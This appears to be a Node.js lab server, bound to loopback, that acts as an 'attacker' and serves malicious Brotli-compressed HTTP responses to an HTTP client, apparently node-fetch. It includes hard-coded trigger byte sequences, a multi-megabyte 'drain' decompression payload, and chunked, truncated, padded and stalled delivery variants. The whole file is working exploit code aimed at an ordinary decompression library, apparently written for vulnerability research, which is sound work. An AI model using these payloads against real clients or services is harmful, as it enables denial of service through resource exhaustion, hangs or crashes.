// phase40a isolated lab: loopback-only "attacker" Brotli response server with payload variants.
// Binds 127.0.0.1 only. Variants: baseline controls, drain23m full/chunked/truncated/extended, short triggers with tails.
'use strict';
const http = require('http');
const zlib = require('zlib');

const PORT = parseInt(process.env.ATTACKER_PORT || '18431', 10);
const hex = (s) => Buffer.from(s.replace(/\s+/g, ''), 'hex');
const T8 = hex('4200800801002082');
const T13 = hex('90004004010040040501014000');
const PREFIX = '8b000046a440861f6aaf2f0409414a104902a57a74f8fdaf473dea518f7ad4a31e';
const UNIT = 'f5a8473dea518f7ad4a31e';
const SUFFIX = '528fe207';

function drain() {
  const n = 2097151;
  const pre = hex(PREFIX), unit = hex(UNIT), suf = hex(SUFFIX);
  const buf = Buffer.alloc(pre.length + unit.length * n + suf.length + 65 + 1);
  let off = 0;
  pre.copy(buf, off); off += pre.length;
  for (let i = 0; i < n; i++) { unit.copy(buf, off); off += unit.length; }
  suf.copy(buf, off); off += suf.length;
  buf.fill(0x20, off, off + 65); off += 65;
  buf[off] = 0x03;
  return buf;
}
const DRAIN = drain();
const PLAIN = Buffer.from('{"hello":"node-fetch-br-control","n":12345}\n'.repeat(64));

function sendFixed(res, body) {
  res.writeHead(200, { 'Content-Type': 'application/json', 'Content-Encoding': 'br', 'Content-Length': String(body.length), 'Connection': 'close' });
  res.end(body);
}
function sendChunked(res, body, k) {
  res.writeHead(200, { 'Content-Type': 'application/json', 'Content-Encoding': 'br', 'Transfer-Encoding': 'chunked' });
  let off = 0;
  (function pump() {
    let n = 0;
    while (off < body.length && n < 4) {
      const end = Math.min(off + k, body.length);
      res.write(body.subarray(off, end));
      off = end; n++;
    }
    if (off < body.length) setImmediate(pump); else res.end();
  })();
}

const server = http.createServer((req, res) => {
  const u = new URL(req.url || '/', 'http://127.0.0.1');
  const p = u.pathname;
  process.stdout.write('REQ ' + JSON.stringify({ p, q: u.search, ae: req.headers['accept-encoding'] || null }) + '\n');
  if (p === '/valid') return sendFixed(res, zlib.brotliCompressSync(PLAIN));
  if (p === '/fake-br') return sendFixed(res, PLAIN);
  if (p === '/trigger8') return sendFixed(res, T8);
  if (p === '/trigger13') return sendFixed(res, T13);
  if (p === '/drain23m') return sendFixed(res, DRAIN);
  if (p === '/drain-chunk') { const k = parseInt(u.searchParams.get('k') || '16384', 10); return sendChunked(res, DRAIN, k); }
  if (p === '/drain-trunc') { const b = parseInt(u.searchParams.get('b') || '0', 10); return sendFixed(res, DRAIN.subarray(0, Math.max(0, Math.min(b, DRAIN.length)))); }
  if (p === '/drain-extra') return sendFixed(res, Buffer.concat([DRAIN, Buffer.alloc(64)]));
  if (p === '/trigger8-tail') { const n = parseInt(u.searchParams.get('n') || '1', 10); return sendFixed(res, Buffer.concat([T8, Buffer.alloc(n)])); }
  if (p === '/trigger13-tail') { const n = parseInt(u.searchParams.get('n') || '1', 10); return sendFixed(res, Buffer.concat([T13, Buffer.alloc(n)])); }
  if (p === '/trigger8-hold' || p === '/trigger13-hold') {
    const body = p === '/trigger8-hold' ? T8 : T13;
    res.writeHead(200, { 'Content-Type': 'application/json', 'Content-Encoding': 'br', 'Transfer-Encoding': 'chunked' });
    res.write(body);
    const t = setTimeout(() => { try { res.end(); } catch (e) { /* ignore */ } }, 60000);
    req.on('close', () => clearTimeout(t));
    return;
  }
  res.writeHead(404); res.end('nope');
});

server.listen(PORT, '127.0.0.1', () => {
  process.stdout.write('ATTACKER_READY ' + PORT + ' drain_bytes=' + DRAIN.length + '\n');
});
